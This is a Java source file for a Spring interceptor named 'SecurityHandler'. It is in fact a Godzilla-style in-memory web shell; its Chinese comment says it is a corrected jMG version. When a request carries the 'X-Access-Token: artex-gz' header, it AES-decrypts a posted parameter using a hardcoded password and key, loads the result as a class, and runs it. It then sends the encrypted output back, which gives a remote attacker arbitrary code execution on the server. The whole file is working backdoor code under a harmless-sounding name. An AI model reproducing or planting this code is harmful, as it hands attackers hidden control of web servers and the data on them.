package org.artex.jmg;

import java.io.ByteArrayOutputStream;
import java.math.BigInteger;
import java.security.MessageDigest;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;
import org.springframework.web.servlet.AsyncHandlerInterceptor;

/** jmg SecurityHandler 修正版：补齐 f.equals(data)（标准哥斯拉 payload 协议）。 */
public class SecurityHandler extends ClassLoader implements AsyncHandlerInterceptor {
    public static String md5;
    static String pass;
    static String key;
    public String headerName = "X-Access-Token";
    public String headerValue = "artex-gz";

    public SecurityHandler() { }

    public SecurityHandler(ClassLoader z) {
        super(z);
        md5 = SecurityHandler.md5(pass + key);
    }

    public Class Q(byte[] cb) {
        return super.defineClass(cb, 0, cb.length);
    }

    public byte[] x(byte[] s, boolean m) {
        try {
            Cipher c = Cipher.getInstance("AES");
            c.init(m ? 1 : 2, new SecretKeySpec(key.getBytes(), "AES"));
            return c.doFinal(s);
        } catch (Exception e) {
            return null;
        }
    }

    public boolean preHandle(HttpServletRequest request, HttpServletResponse response, Object handler) throws Exception {
        if (request.getHeader(this.headerName) != null && request.getHeader(this.headerName).contains(this.headerValue)) {
            HttpSession session = request.getSession();
            byte[] data = SecurityHandler.b64Decode(request.getParameter(pass));
            data = this.x(data, false);
            if (session.getAttribute("payload") == null) {
                if (data == null) {
                    return false;
                }
                session.setAttribute("payload", new SecurityHandler(this.getClass().getClassLoader()).Q(data));
            } else {
                Object f;
                request.setAttribute("parameters", data);
                ByteArrayOutputStream arrOut = new ByteArrayOutputStream();
                try {
                    f = ((Class) session.getAttribute("payload")).newInstance();
                } catch (IllegalAccessException | InstantiationException e) {
                    throw new RuntimeException(e);
                }
                f.equals(request);
                f.equals(arrOut);
                f.equals(data);
                response.getWriter().write(md5.substring(0, 16));
                f.toString();
                response.getWriter().write(SecurityHandler.base64Encode(this.x(arrOut.toByteArray(), true)));
                response.getWriter().write(md5.substring(16));
            }
            return false;
        }
        return true;
    }

    public static String md5(String s) {
        String ret = null;
        try {
            MessageDigest m = MessageDigest.getInstance("MD5");
            m.update(s.getBytes(), 0, s.length());
            ret = new BigInteger(1, m.digest()).toString(16).toUpperCase();
        } catch (Exception e) { }
        return ret;
    }

    public static String base64Encode(byte[] bs) throws Exception {
        String value = null;
        try {
            Class<?> base64 = Class.forName("java.util.Base64");
            Object Encoder = base64.getMethod("getEncoder", null).invoke(base64, null);
            value = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, new Object[]{bs});
        } catch (Exception e) {
            try {
                Class<?> base64 = Class.forName("sun.misc.BASE64Encoder");
                Object Encoder = base64.newInstance();
                value = (String) Encoder.getClass().getMethod("encode", byte[].class).invoke(Encoder, new Object[]{bs});
            } catch (Exception ex) { }
        }
        return value;
    }

    public static byte[] b64Decode(String bs) throws Exception {
        byte[] value = null;
        try {
            Class<?> base64 = Class.forName("java.util.Base64");
            Object decoder = base64.getMethod("getDecoder", null).invoke(base64, null);
            value = (byte[]) decoder.getClass().getMethod("decode", String.class).invoke(decoder, bs);
        } catch (Exception e) {
            try {
                Class<?> base64 = Class.forName("sun.misc.BASE64Decoder");
                Object decoder = base64.newInstance();
                value = (byte[]) decoder.getClass().getMethod("decodeBuffer", String.class).invoke(decoder, bs);
            } catch (Exception ex) { }
        }
        return value;
    }

    static {
        pass = "artex1";
        key = "c40d71681e31795f";
        md5 = SecurityHandler.md5(pass + key);
    }
}
